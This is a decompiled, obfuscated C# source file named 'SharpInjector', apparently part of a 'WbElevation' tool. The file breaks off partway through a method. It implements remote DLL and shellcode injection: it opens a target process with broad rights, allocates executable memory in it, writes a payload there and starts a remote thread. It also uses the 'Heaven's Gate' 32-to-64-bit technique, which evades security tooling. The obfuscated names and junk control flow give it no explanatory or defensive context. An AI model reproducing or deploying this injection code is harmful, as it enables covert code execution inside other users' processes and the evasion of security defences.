using System;
using System.Collections.Generic;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using Si44GQZjOZUo8y5CaTo;
using iJGS0KSKPRob5vBdXYQ;
using kmDVaHMryI7Iud0MWO7;

namespace WbElevation.Helpers;

public static class SharpInjector
{
	public enum DllArchitecture
	{
		X86,
		X64,
		AnyCpu
	}

	public enum InjectionStatusCode
	{
		SUCCESS,
		COULDNT_OPEN_PROCESS,
		WRONG_DLL_ARCH_FOR_PROCESS_ARCH,
		COULDNT_WRITE_TO_PROCESS,
		COULDNT_CREATE_REMOTE_THREAD,
		COULDNT_GET_REMOTE_PROCEDURE_HANDLE,
		SHELLCODE_RETURNED_BAD_RESULT,
		HEAVENSGATE_NON_OPERATIONAL,
		COULDNT_GET_NTDLL_FROM_HEAVENSGATE,
		EXCEEDED_TIMEOUT,
		COULDNT_GET_EXITCODE
	}

	private static byte[] vWwZR0fQBx;

	private static byte[] nSwZXHdJsf;

	private static byte[] QEdZ5MwBie;

	internal static SharpInjector wCkQw7UOnWdCJsLJOTS;

	public static IntPtr GetProcessHandleWithRequiredRights(int pid)
	{
		uint num = 1024u;
		uint num2 = 8u;
		uint num3 = 32u;
		uint num4 = 16u;
		return eZ256sZBphwC8Vs8tIx.noWZfubs83(2 | num | num2 | num3 | num4, _0020: false, (uint)pid);
	}

	public static InjectionStatusCode Inject(int PID, byte[] DllBytes, string NameSpace, string Class, string Method, DllArchitecture dllArchitecture, uint MaxShellCodeWaitTime = 1000u)
	{
		IntPtr intPtr = Wph586UR8LueVYZHe18(PID);
		if (!fsLFmDUXgcPMKD2mgP7(intPtr, IntPtr.Zero))
		{
			int num = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_453f9ef766784730b443399b79e99c1d != 0)
			{
				num = 0;
			}
			switch (num)
			{
			default:
			{
				InjectionStatusCode result = Inject(intPtr, DllBytes, NameSpace, Class, Method, dllArchitecture, MaxShellCodeWaitTime);
				eZ256sZBphwC8Vs8tIx.S4ZZ34Og5v(intPtr);
				return result;
			}
			}
		}
		return InjectionStatusCode.COULDNT_OPEN_PROCESS;
	}

	private static bool Bp2Z20hp15(IntPtr P_0)
	{
		bool flag;
		try
		{
			eZ256sZBphwC8Vs8tIx.caUZYO8EAe(P_0, out flag);
		}
		catch
		{
			bool flag2 = FIvUOTU5j7lKYXcxVgQ();
			int num = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ab0c9c71a89142dab1bfa949567faaa4 == 0)
			{
				num = 0;
			}
			return num switch
			{
				_ => flag2, 
			};
		}
		return !flag;
	}

	public static InjectionStatusCode Inject(IntPtr ProcessHandle, byte[] DllBytes, string NameSpace, string Class, string Method, DllArchitecture dllArchitecture, uint MaxShellCodeWaitTime = 1000u)
	{
		int num = 2;
		int num2 = num;
		bool flag = default(bool);
		while (true)
		{
			switch (num2)
			{
			case 3:
				if (dllArchitecture == DllArchitecture.X86)
				{
					return InjectionStatusCode.WRONG_DLL_ARCH_FOR_PROCESS_ARCH;
				}
				goto IL_00c0;
			case 1:
				if (flag)
				{
					goto case 3;
				}
				if (dllArchitecture == DllArchitecture.X64)
				{
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_94a30ecfe108445793116c16689f40cf != 0)
					{
						num2 = 0;
					}
					break;
				}
				goto IL_00c0;
			default:
				return InjectionStatusCode.WRONG_DLL_ARCH_FOR_PROCESS_ARCH;
			case 2:
				{
					flag = Bp2Z20hp15(ProcessHandle);
					num2 = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_90878a188ca14028a4eb8ad5b1631513 == 0)
					{
						num2 = 1;
					}
					break;
				}
				IL_00c0:
				if (flag)
				{
					return vNeZ4Tvjtg(ProcessHandle, DllBytes, NameSpace, Class, Method, MaxShellCodeWaitTime);
				}
				return YKjZ1vtJCq(ProcessHandle, DllBytes, NameSpace, Class, Method, MaxShellCodeWaitTime);
			}
		}
	}

	public static byte[] GetCurrentSelfBytes()
	{
		Assembly executingAssembly = Assembly.GetExecutingAssembly();
		return (byte[])executingAssembly.GetType().GetMethod("GetRawBytes", BindingFlags.Instance | BindingFlags.NonPublic).Invoke(executingAssembly, null);
	}

	public static InjectionStatusCode Inject(IntPtr ProcessHandle, Action function, uint MaxShellCodeWaitTime = 1000u, byte[] ExtraDataAtInjectEnd = null)
	{
		int num = 3;
		int num2 = num;
		byte[] array = default(byte[]);
		while (true)
		{
			switch (num2)
			{
			case 2:
				throw new Exception("the supplied method needs to be static!");
			case 4:
				QEdZ5MwBie = (byte[])zcIf25UmBEyM8O8SQbI();
				goto IL_006b;
			case 3:
				if (function.Method.IsStatic)
				{
					if (QEdZ5MwBie == null)
					{
						num2 = 4;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8c0a9b4f47c443d2bfe60ead5eec5404 != 0)
						{
							num2 = 0;
						}
						break;
					}
					goto IL_006b;
				}
				num2 = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_c610a6689fbb4528b41afcb43e6534ff != 0)
				{
					num2 = 2;
				}
				break;
			case 1:
				return Inject(ProcessHandle, array, Nwbd9KUTRW1GCafQeMm(function.Method).Namespace, Nwbd9KUTRW1GCafQeMm(function.Method).Name, ((MemberInfo)SZ9HfuUIP9LT7uEUBxv(function)).Name, P84ZO6D7sU(), MaxShellCodeWaitTime);
			default:
				{
					array = new byte[QEdZ5MwBie.Length + ExtraDataAtInjectEnd.Length];
					rHP8g7Ug45yRWub9pt8(QEdZ5MwBie, 0, array, 0, QEdZ5MwBie.Length);
					Buffer.BlockCopy(ExtraDataAtInjectEnd, 0, array, QEdZ5MwBie.Length, ExtraDataAtInjectEnd.Length);
					num2 = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_7eea5fea1c65484982e26d7f6a0ceb69 != 0)
					{
						num2 = 1;
					}
					break;
				}
				IL_006b:
				array = QEdZ5MwBie;
				if (ExtraDataAtInjectEnd != null)
				{
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_7bbd988598524750a3ec0c2b83687b12 == 0)
					{
						num2 = 0;
					}
					break;
				}
				goto case 1;
			}
		}
	}

	public static InjectionStatusCode Inject(int PID, Action function, uint MaxShellCodeWaitTimeMilli = 1000u, byte[] ExtraDataAtInjectEnd = null)
	{
		int num = 1;
		int num2 = num;
		IntPtr intPtr = default(IntPtr);
		while (true)
		{
			switch (num2)
			{
			default:
			{
				if (fsLFmDUXgcPMKD2mgP7(intPtr, IntPtr.Zero))
				{
					return InjectionStatusCode.COULDNT_OPEN_PROCESS;
				}
				InjectionStatusCode result = Inject(intPtr, function, MaxShellCodeWaitTimeMilli, ExtraDataAtInjectEnd);
				eZ256sZBphwC8Vs8tIx.S4ZZ34Og5v(intPtr);
				return result;
			}
			case 1:
				intPtr = Wph586UR8LueVYZHe18(PID);
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6469278c15814696ac48335a22eea3f3 != 0)
				{
					num2 = 0;
				}
				break;
			}
		}
	}

	private static DllArchitecture P84ZO6D7sU()
	{
		((Module)WfBlp8UAe1ctZDKyYa7(jfXvk7UQFhRAquFc9V1())).GetPEKind(out PortableExecutableKinds peKind, out ImageFileMachine machine);
		int num;
		if ((peKind & PortableExecutableKinds.PE32Plus) != PortableExecutableKinds.PE32Plus)
		{
			if (machine == ImageFileMachine.I386)
			{
				num = 2;
				goto IL_0010;
			}
		}
		else
		{
			if (machine == ImageFileMachine.AMD64)
			{
				goto IL_0051;
			}
			if (machine == ImageFileMachine.IA64)
			{
				num = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d141720b702640f2ae2fd074ceaf7beb == 0)
				{
					num = 1;
				}
				goto IL_0010;
			}
		}
		return DllArchitecture.AnyCpu;
		IL_0010:
		while (true)
		{
			switch (num)
			{
			case 1:
				break;
			default:
				return DllArchitecture.X86;
			case 2:
				if ((peKind & PortableExecutableKinds.Required32Bit) != PortableExecutableKinds.Required32Bit)
				{
					return DllArchitecture.AnyCpu;
				}
				num = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_453f9ef766784730b443399b79e99c1d == 0)
				{
					num = 0;
				}
				continue;
			}
			break;
		}
		goto IL_0051;
		IL_0051:
		return DllArchitecture.X64;
	}

	private static InjectionStatusCode YKjZ1vtJCq(IntPtr P_0, byte[] P_1, string P_2, string P_3, string P_4, uint P_5 = 1000u)
	{
		uint num = 4096u;
		uint num2 = 8192u;
		int num3 = 23;
		IntPtr threadHandle = default(IntPtr);
		IntPtr intPtr3 = default(IntPtr);
		uint num11 = default(uint);
		uint desiredAccess = default(uint);
		IntPtr intPtr2 = default(IntPtr);
		int count = default(int);
		List<byte> list = default(List<byte>);
		uint remoteProcAddress32Bit3 = default(uint);
		string text = default(string);
		byte[] array = default(byte[]);
		uint remoteProcAddress32Bit2 = default(uint);
		IntPtr intPtr = default(IntPtr);
		uint value = default(uint);
		uint num10 = default(uint);
		uint remoteProcAddress32Bit = default(uint);
		uint num4 = default(uint);
		uint num5 = default(uint);
		uint num7 = default(uint);
		uint num6 = default(uint);
		while (true)
		{
			int num12;
			switch (num3)
			{
			case 1:
				if (eZ256sZBphwC8Vs8tIx.NtWaitForSingleObject(threadHandle, Alertable: false, intPtr3) != 0)
				{
					num3 = 17;
					break;
				}
				Marshal.FreeHGlobal(intPtr3);
				num3 = 6;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8c04cc63d6fa45c09808165618d470e4 != 0)
				{
					num3 = 25;
				}
				break;
			case 25:
				num11 = (uint)Marshal.SizeOf(typeof(InternalStructs.THREAD_BASIC_INFORMATION));
				num3 = 27;
				break;
			case 9:
				if (eZ256sZBphwC8Vs8tIx.NtCreateThreadEx(ref threadHandle, desiredAccess, IntPtr.Zero, P_0, intPtr2 + count, intPtr2, inCreateSuspended: false, 0, 0, 0, IntPtr.Zero) != 0)
				{
					num3 = 5;
					break;
				}
				intPtr3 = Marshal.AllocHGlobal(8);
				num3 = 4;
				break;
			case 8:
				list = new List<byte>();
				list.AddRange(BitConverter.GetBytes(remoteProcAddress32Bit3));
				num12 = 2;
				goto IL_000c;
			case 3:
				list.AddRange((IEnumerable<byte>)hXayqqBZGFEGFS0SH7Q(vfu6yYBNuuDxXQRb35G(), text));
				list.AddRange(new byte[2]);
				num12 = 6;
				goto IL_000c;
			default:
				count = list.Count;
				num3 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d817f9350c03405487282710a4f1954c == 0)
				{
					num3 = 13;
				}
				break;
			case 6:
				list.AddRange((IEnumerable<byte>)dhWnFuUzSCQkbFu1oSE((uint)((P_4.Length + 1) * 2)));
				list.AddRange(Encoding.Unicode.GetBytes(P_4));
				list.AddRange(new byte[2]);
				num3 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_93767795ab8c4dca9bcf8000910a7fcd != 0)
				{
					num3 = 0;
				}
				break;
			case 17:
				Marshal.FreeHGlobal(intPtr3);
				return InjectionStatusCode.EXCEEDED_TIMEOUT;
			case 10:
				return InjectionStatusCode.SHELLCODE_RETURNED_BAD_RESULT;
			case 22:
				return InjectionStatusCode.COULDNT_GET_EXITCODE;
			case 15:
				if (fsLFmDUXgcPMKD2mgP7(intPtr2, IntPtr.Zero))
				{
					return InjectionStatusCode.COULDNT_WRITE_TO_PROCESS;
				}
				if (Utils32.WriteBytesToProcess32(P_0, intPtr2, array))
				{
					threadHandle = IntPtr.Zero;
					num3 = 9;
				}
				else
				{
					num3 = 21;
				}
				break;
			case 24:
				list.AddRange(BitConverter.GetBytes(remoteProcAddress32Bit2));
				num3 = 20;
				break;
			case 27:
			{
				intPtr = Marshal.AllocHGlobal((int)num11);
				if (eZ256sZBphwC8Vs8tIx.NtQueryInformationThread(threadHandle, InternalStructs.THREADINFOCLASS.ThreadBasicInformation, intPtr, num11, out var _) != 0)
				{
					num12 = 18;
					goto IL_000c;
				}
				InternalStructs.THREAD_BASIC_INFORMATION? tHREAD_BASIC_INFORMATION = Marshal.PtrToStructure<InternalStructs.THREAD_BASIC_INFORMATION>(intPtr);
				tPXLufB8h36VyJ5f5G0(intPtr);
				if (tHREAD_BASIC_INFORMATION.ExitStatus != uint.MaxValue)
				{
					return InjectionStatusCode.SUCCESS;
				}
				num3 = 10;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_f557cbc46a0148bd9dea12ef9363f841 != 0)
				{
					num3 = 1;
				}
				break;
			}
			case 20:
				list.AddRange(BitConverter.GetBytes(value));
				list.AddRange((IEnumerable<byte>)dhWnFuUzSCQkbFu1oSE(num10));
				list.AddRange(BitConverter.GetBytes((uint)((bNjef0BJWHBrC6HbBMg(text) + 1) * 2)));
				num3 = 3;
				break;
			case 18:
				Marshal.FreeHGlobal(intPtr);
				num3 = 22;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0cba34d5b965485a904db017511b8e9b != 0)
				{
					num3 = 13;
				}
				break;
			case 7:
				if (remoteProcAddress32Bit != 0 && num4 != 0 && num5 != 0)
				{
					if (remoteProcAddress32Bit2 == 0)
					{
						num3 = 6;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_130a4f42769b4159bdfd1df4f42ff1bc == 0)
						{
							num3 = 16;
						}
					}
					else
					{
						value = (uint)(int)intPtr2;
						num3 = 14;
					}
					break;
				}
				goto case 16;
			case 4:
				Marshal.WriteInt64(intPtr3, (0L - (long)(P_5 * 1000000)) / 100);
				num3 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1047d74e9701481e8cfd57a80e444648 != 0)
				{
					num3 = 1;
				}
				break;
			case 13:
				list.AddRange(nSwZXHdJsf);
				array = (byte[])YrKa1FBuCTp2WsWQNwZ(list);
				intPtr2 = eZ256sZBphwC8Vs8tIx.AXwZdXIv9O(P_0, IntPtr.Zero, cjk3YHBifQTJaiW4WU2((ulong)array.Length), num | num2, num7);
				num3 = 15;
				break;
			case 14:
				num10 = (uint)P_1.Length;
				num3 = 2;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1f921a523c5f41988c1bb05e57e0b410 == 0)
				{
					num3 = 8;
				}
				break;
			case 11:
				if (intPtr2 == IntPtr.Zero)
				{
					num3 = 19;
					break;
				}
				if (!Utils32.WriteBytesToProcess32(P_0, intPtr2, P_1))
				{
					return InjectionStatusCode.COULDNT_WRITE_TO_PROCESS;
				}
				try
				{
					uint remoteModuleHandle32Bit = Utils32.GetRemoteModuleHandle32Bit(P_0, "kernel32.dll");
					int num8 = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_88f932ab9ad24188be3507a0e0e22289 != 0)
					{
						num8 = 1;
					}
					while (true)
					{
						switch (num8)
						{
						default:
							remoteProcAddress32Bit2 = Utils32.GetRemoteProcAddress32Bit(P_0, remoteModuleHandle32Bit, "GetProcAddress");
							goto end_IL_054e;
						case 1:
							remoteProcAddress32Bit3 = Utils32.GetRemoteProcAddress32Bit(P_0, remoteModuleHandle32Bit, "HeapAlloc");
							remoteProcAddress32Bit = Utils32.GetRemoteProcAddress32Bit(P_0, remoteModuleHandle32Bit, "HeapFree");
							num8 = 2;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_e75b364a9cc84cb6bf86157be33c465a != 0)
							{
								num8 = 0;
							}
							break;
						case 2:
							num4 = k5yaDxUnUoaHeyPQN8N(P_0, remoteModuleHandle32Bit, "GetProcessHeap");
							num5 = k5yaDxUnUoaHeyPQN8N(P_0, remoteModuleHandle32Bit, "LoadLibraryA");
							num8 = 0;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6d42ef378ba34dae959fbb44b007a68f == 0)
							{
								num8 = 0;
							}
							break;
						}
						continue;
						end_IL_054e:
						break;
					}
				}
				catch
				{
					int num9 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_89c7070af56a4aa08a61eabe6a1d6035 == 0)
					{
						num9 = 0;
					}
					return num9 switch
					{
						_ => InjectionStatusCode.COULDNT_GET_REMOTE_PROCEDURE_HANDLE, 
					};
				}
				if (remoteProcAddress32Bit3 == 0)
				{
					num3 = 26;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_770875ab22ca47e1bd74b127ce8b1f0d != 0)
					{
						num3 = 16;
					}
					break;
				}
				goto case 7;
			case 23:
				num7 = 64u;
				num6 = 4u;
				num3 = 12;
				break;
			case 16:
			case 26:
				return InjectionStatusCode.COULDNT_GET_REMOTE_PROCEDURE_HANDLE;
			case 21:
				return InjectionStatusCode.COULDNT_WRITE_TO_PROCESS;
			case 12:
				desiredAccess = 2097151u;
				text = (string)buohuaUtjKvDG9sBAsN(P_2, ".", P_3);
				intPtr2 = eZ256sZBphwC8Vs8tIx.AXwZdXIv9O(P_0, IntPtr.Zero, (UIntPtr)(ulong)P_1.Length, num | num2, num6);
				num3 = 11;
				break;
			case 2:
				list.AddRange((IEnumerable<byte>)dhWnFuUzSCQkbFu1oSE(remoteProcAddress32Bit));
				list.AddRange(BitConverter.GetBytes(num4));
				list.AddRange((IEnumerable<byte>)dhWnFuUzSCQkbFu1oSE(num5));
				num3 = 15;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_82dddd709066400abe03a0b02fec5ef8 == 0)
				{
					num3 = 24;
				}
				break;
			case 19:
				return InjectionStatusCode.COULDNT_WRITE_TO_PROCESS;
			case 5:
				{
					return InjectionStatusCode.COULDNT_CREATE_REMOTE_THREAD;
				}
				IL_000c:
				num3 = num12;
				break;
			}
		}
	}

	private static InjectionStatusCode vNeZ4Tvjtg(IntPtr P_0, byte[] P_1, string P_2, string P_3, string P_4, uint P_5 = 1000u)
	{
		uint num = 4096u;
		uint num2 = 8192u;
		int num3 = 1;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_dbe92a4d709649ae94af33da55439deb == 0)
		{
			num3 = 15;
		}
		IntPtr intPtr2 = default(IntPtr);
		byte[] array = default(byte[]);
		uint num12 = default(uint);
		uint num4 = default(uint);
		uint num11 = default(uint);
		string text = default(string);
		IntPtr threadHandle = default(IntPtr);
		IntPtr intPtr5 = default(IntPtr);
		List<byte> list = default(List<byte>);
		ulong remoteProcAddress64Bit = default(ulong);
		ulong num5 = default(ulong);
		ulong remoteProcAddress64Bit2 = default(ulong);
		ulong remoteProcAddress64Bit3 = default(ulong);
		IntPtr intPtr3 = default(IntPtr);
		uint num8 = default(uint);
		IntPtr intPtr6 = default(IntPtr);
		ulong procAddress = default(ulong);
		ulong value = default(ulong);
		IntPtr intPtr = default(IntPtr);
		uint num13 = default(uint);
		int count = default(int);
		ulong num10 = default(ulong);
		IntPtr intPtr4 = default(IntPtr);
		ulong procAddress2 = default(ulong);
		ulong remoteProcAddress64Bit4 = default(ulong);
		ulong value2 = default(ulong);
		ulong num14 = default(ulong);
		ulong function = default(ulong);
		while (true)
		{
			uint exitStatus;
			switch (num3)
			{
			case 16:
				intPtr2 = eZ256sZBphwC8Vs8tIx.AXwZdXIv9O(P_0, IntPtr.Zero, (UIntPtr)(ulong)array.Length, num | num2, num12);
				num3 = 20;
				break;
			case 19:
				return InjectionStatusCode.COULDNT_GET_NTDLL_FROM_HEAVENSGATE;
			case 42:
				num4 = 4u;
				num3 = 17;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_eb3a15d58c584d2b94de1658e296d4b2 != 0)
				{
					num3 = 14;
				}
				break;
			case 11:
				return InjectionStatusCode.SHELLCODE_RETURNED_BAD_RESULT;
			case 17:
				num11 = 2097151u;
				text = P_2 + "." + P_3;
				num3 = 8;
				break;
			case 12:
				if (eZ256sZBphwC8Vs8tIx.NtWaitForSingleObject(threadHandle, Alertable: false, intPtr5) != 0)
				{
					tPXLufB8h36VyJ5f5G0(intPtr5);
					num3 = 8;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_55dbbd7190274126a63d99f48ec01573 == 0)
					{
						num3 = 14;
					}
				}
				else
				{
					tPXLufB8h36VyJ5f5G0(intPtr5);
					num3 = 9;
				}
				break;
			case 18:
				return InjectionStatusCode.COULDNT_WRITE_TO_PROCESS;
			default:
				list.AddRange(BitConverter.GetBytes(remoteProcAddress64Bit));
				list.AddRange(BitConverter.GetBytes(num5));
				list.AddRange((IEnumerable<byte>)rt7LPkBSCwNfaiRf6F3(remoteProcAddress64Bit2));
				list.AddRange(BitConverter.GetBytes(remoteProcAddress64Bit3));
				num3 = 43;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9835316c23234b9f8c9ec541feb2c772 == 0)
				{
					num3 = 39;
				}
				break;
			case 15:
				num12 = 64u;
				num3 = 42;
				break;
			case 38:
				return InjectionStatusCode.HEAVENSGATE_NON_OPERATIONAL;
			case 31:
				return InjectionStatusCode.EXCEEDED_TIMEOUT;
			case 36:
				Marshal.FreeHGlobal(intPtr3);
				num3 = 26;
				break;
			case 26:
				num8 = (uint)Marshal.SizeOf(typeof(InternalStructs64.THREAD_BASIC_INFORMATION64));
				num3 = 28;
				break;
			case 10:
				return InjectionStatusCode.COULDNT_CREATE_REMOTE_THREAD;
			case 28:
			{
				intPtr6 = rDawfDBjo9ld11GiAPe((int)num8);
				if (HeavensGate.Execute64(procAddress, value, 0uL, (ulong)kpOUcOBK0R6nVfpex83(intPtr6), num8, 0uL) != 0L)
				{
					num3 = 34;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1b16209f2f554a28b04d58d4b485e52c == 0)
					{
						num3 = 13;
					}
					break;
				}
				InternalStructs64.THREAD_BASIC_INFORMATION64? tHREAD_BASIC_INFORMATION2 = Marshal.PtrToStructure<InternalStructs64.THREAD_BASIC_INFORMATION64>(intPtr6);
				tPXLufB8h36VyJ5f5G0(intPtr6);
				exitStatus = tHREAD_BASIC_INFORMATION2.ExitStatus;
				goto IL_0550;
			}
			case 5:
			{
				if (eZ256sZBphwC8Vs8tIx.NtQueryInformationThread(threadHandle, InternalStructs.THREADINFOCLASS.ThreadBasicInformation, intPtr, num13, out var _) == 0)
				{
					num3 = 23;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_670e789375a6460ea74bb17ecb5fbcdb != 0)
					{
						num3 = 10;
					}
					break;
				}
				goto case 4;
			}
			case 29:
				threadHandle = IntPtr.Zero;
				if (eZ256sZBphwC8Vs8tIx.NtCreateThreadEx(ref threadHandle, num11, IntPtr.Zero, P_0, intPtr2 + count, intPtr2, inCreateSuspended: false, 0, 0, 0, IntPtr.Zero) != 0)
				{
					return InjectionStatusCode.COULDNT_CREATE_REMOTE_THREAD;
				}
				intPtr5 = Marshal.AllocHGlobal(8);
				q8Btg8BGtoClN8eL6jT(intPtr5, (0L - (long)(P_5 * 1000000)) / 100);
				num3 = 12;
				break;
			case 35:
				procAddress = HeavensGate.GetProcAddress64(num10, "NtQueryInformationThread");
				intPtr4 = rDawfDBjo9ld11GiAPe(8);
				if (HeavensGate.Execute64(procAddress2, (ulong)(long)intPtr4, num11, 0uL, (ulong)(long)P_0, (ulong)kpOUcOBK0R6nVfpex83(intPtr2 + count), (ulong)(long)intPtr2, 0uL, 0uL, 0uL, 0uL, 0uL) == 0L)
				{
					value = Marshal.PtrToStructure<InternalStructs.ULONGRESULT>(intPtr4).Value;
					num3 = 22;
					break;
				}
				goto case 40;
			case 25:
				return InjectionStatusCode.COULDNT_WRITE_TO_PROCESS;
			case 1:
				count = list.Count;
				list.AddRange(vWwZR0fQBx);
				array = (byte[])YrKa1FBuCTp2WsWQNwZ(list);
				num3 = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_21971cf0b6d74b44819a931d80f1ffb6 != 0)
				{
					num3 = 16;
				}
				break;
			case 24:
				if (num5 == 0L)
				{
					goto case 41;
				}
				if (remoteProcAddress64Bit2 == 0L)
				{
					num3 = 41;
					break;
				}
				goto case 33;
			case 44:
				Marshal.WriteInt64(intPtr3, (0L - (long)(P_5 * 1000000)) / 100);
				num3 = 30;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0bc8b267bfa54292a9e9e8a4dbf325d8 != 0)
				{
					num3 = 22;
				}
				break;
			case 37:
				if (remoteProcAddress64Bit != 0L)
				{
					goto case 24;
				}
				goto case 41;
			case 21:
				intPtr3 = rDawfDBjo9ld11GiAPe(8);
				num3 = 44;
				break;
			case 43:
				list.AddRange((IEnumerable<byte>)rt7LPkBSCwNfaiRf6F3(remoteProcAddress64Bit4));
				list.AddRange(BitConverter.GetBytes(value2));
				list.AddRange((IEnumerable<byte>)rt7LPkBSCwNfaiRf6F3(num14));
				num3 = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_b35f1401443a4a88ad814dd0a9ee33c8 != 0)
				{
					num3 = 39;
				}
				break;
			case 30:
				if (HeavensGate.Execute64(function, value, 0uL, (ulong)(long)intPtr3) == 0L)
				{
					num3 = 36;
					break;
				}
				Marshal.FreeHGlobal(intPtr3);
				num3 = 31;
				break;
			case 22:
				tPXLufB8h36VyJ5f5G0(intPtr4);
				num3 = 21;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0cba34d5b965485a904db017511b8e9b != 0)
				{
					num3 = 15;
				}
				break;
			case 32:
				return InjectionStatusCode.COULDNT_WRITE_TO_PROCESS;
			case 6:
				list.AddRange(new byte[2]);
				num3 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_32a0acd33c194fc19bcf3385586eaf76 != 0)
				{
					num3 = 1;
				}
				break;
			case 41:
				return InjectionStatusCode.COULDNT_GET_REMOTE_PROCEDURE_HANDLE;
			case 7:
				value2 = (ulong)kpOUcOBK0R6nVfpex83(intPtr2);
				num14 = (ulong)P_1.Length;
				list = new List<byte>();
				num3 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a620c6834f464ec6b7d7d8deb5e87221 == 0)
				{
					num3 = 0;
				}
				break;
			case 34:
				Marshal.FreeHGlobal(intPtr6);
				return InjectionStatusCode.COULDNT_GET_EXITCODE;
			case 4:
				Marshal.FreeHGlobal(intPtr);
				num3 = 3;
